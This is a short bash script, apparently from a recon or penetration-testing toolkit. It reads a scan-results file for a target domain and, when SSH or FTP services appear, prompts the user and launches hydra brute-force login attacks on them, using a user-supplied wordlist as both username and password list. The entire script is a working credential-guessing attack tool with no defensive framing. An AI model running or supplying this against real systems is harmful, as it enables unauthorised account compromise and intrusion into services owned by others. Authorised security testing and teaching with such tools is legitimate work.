#!/usr/bin/env bash
domain=$1
results=$2
ssh=$(grep -c "ssh" "$results" 2>/dev/null || echo 0)
ftp=$(grep -c "ftp" "$results" 2>/dev/null || echo 0)

function dict {
    read -r -p "Enter Dictionary List: " wordlist
}

if [ "$ftp" -ne 0 ]; then
    echo "[+] FTP Service Found!"
    while true; do
        read -r -p "Do You Want To Bruteforce FTP? " answer
        case $answer in
            [Yy]* ) dict; hydra -L "$wordlist" -P "$wordlist" "$domain" ftp; break;;
            [Nn]* ) break;;
             * ) echo "Please Answer yes or no.";;
        esac
    done
fi

if [ "$ssh" -ne 0 ]; then
    echo "[+] SSH Service Found!"
    while true; do
        read -r -p "Do You Want To Bruteforce SSH? " answer
        case $answer in
            [Yy]* ) dict; hydra -L "$wordlist" -P "$wordlist" "$domain" ssh; break;;
            [Nn]* ) break;;
             * ) echo "Please Answer yes or no.";;
        esac
    done
fi